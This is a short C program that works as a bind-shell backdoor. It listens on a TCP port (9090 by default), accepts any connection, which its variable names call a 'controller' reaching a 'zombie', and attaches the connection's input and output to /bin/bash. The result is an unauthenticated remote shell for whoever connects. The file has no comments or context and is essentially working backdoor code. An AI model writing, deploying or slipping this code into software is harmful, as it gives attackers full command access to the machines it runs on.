#include <unistd.h>
#include <stdlib.h>
#include <stdio.h>
#include <sys/wait.h>
#include <sys/socket.h>
#include <errno.h>
#include "utils.h"


static void child_handler(int signum) {
    (void) signum;

    while (waitpid(-1, NULL, WNOHANG) > 0) {
    }
}

static int accept_controller(int zombie_fd) {
    int controller_fd;

    while (1) {
        controller_fd = accept(zombie_fd, NULL, NULL);

        if (controller_fd >= 0) {
            return controller_fd;
        }

        if (errno == EINTR) {
            continue;
        }

        perror("accept");
        exit(EXIT_FAILURE);
    }
}

int main(int argc, char *argv[]) {
    int port = 9090;

    if (argc == 2) {
        port = atoi(argv[1]);
    } else if (argc > 2) {
        fprintf(stderr, "Usage: %s [port]\n", argv[0]);
        return EXIT_FAILURE;
    }

    ssigaction(SIGCHLD, child_handler);

    int zombie_fd = ssocket();

    sbind(port, zombie_fd);
    slisten(zombie_fd, 10);

    while (1) {
        int controller_fd = accept_controller(zombie_fd);

        int pid = sfork();

        if (pid == 0) {
            sclose(zombie_fd);

            sdup2(controller_fd, 0);
            sdup2(controller_fd, 1);
            sdup2(controller_fd, 2);

            sclose(controller_fd);

            sexecl("/bin/bash", "bash", NULL);
        } else {
            sclose(controller_fd);
        }
    }

    return EXIT_SUCCESS;
}